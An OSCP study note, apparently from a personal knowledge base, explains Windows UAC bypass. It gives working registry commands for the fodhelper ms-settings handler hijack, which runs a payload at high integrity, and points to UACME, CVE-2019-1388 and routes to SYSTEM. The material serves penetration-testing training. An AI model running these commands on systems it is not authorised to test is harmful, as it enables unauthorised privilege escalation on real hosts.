---
title: UAC bypass
description: Move from a medium-integrity admin token to high integrity without a
  password prompt, via auto-elevating handler hijacks like fodhelper.
tags:
  - oscp
  - techniques
  - windows
  - privilege-escalation
  - uac
---

# UAC bypass

[[OSCP/05-Windows-Escalation/README|Phase guide]] · [[OSCP/05-Windows-Escalation/Windows-Privilege-Escalation|Privesc overview]]

Use this when you are **already a member of the local Administrators group** but running in a medium-integrity (unelevated) context — `whoami /groups` shows the Administrators SID as *deny-only* / UAC-filtered. A UAC bypass gets you to a high-integrity token without a consent prompt. It does **not** help if you are not actually an admin.

## Confirm you are UAC-filtered

```cmd
whoami /groups                                                                      # Administrators SID marked "deny only"?
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA   # 0x1 = UAC on
```

## fodhelper (ms-settings handler hijack)

`fodhelper.exe` auto-elevates and opens the `ms-settings:` handler. Point that handler at your payload, then launch it:

```cmd
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "C:\Windows\Temp\payload.exe" /f   # handler payload (or cmd.exe)
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /t REG_SZ /f       # empty DelegateExecute triggers the bypass
fodhelper.exe                                                                                         # auto-elevates and runs your command at high integrity
reg delete "HKCU\Software\Classes\ms-settings" /f                                                     # cleanup
```

## Other approaches

- **UACME** ([hfiref0x/UACME](https://github.com/hfiref0x/UACME)) bundles 70+ auto-elevation bypasses (fodhelper, computerdefaults, sdclt, DLL search-order, etc.) — pick one your target's build is vulnerable to.
- **CVE-2019-1388** (hhupd consent-UI) works on older unpatched hosts.
- UAC has four notification levels (High, Medium = default, Low, Never Notify); the default allows several silent handler hijacks.

High integrity is not SYSTEM. For SYSTEM from an admin/high-integrity context, use a Potato via [[OSCP/05-Windows-Escalation/Token-Privilege-Abuse#SeImpersonate / SeAssignPrimaryToken -> SYSTEM (Potato suite)|SeImpersonate]], `PsExec -s`, or a service. Confirm the integrity level after the bypass and remove the registry keys you added.
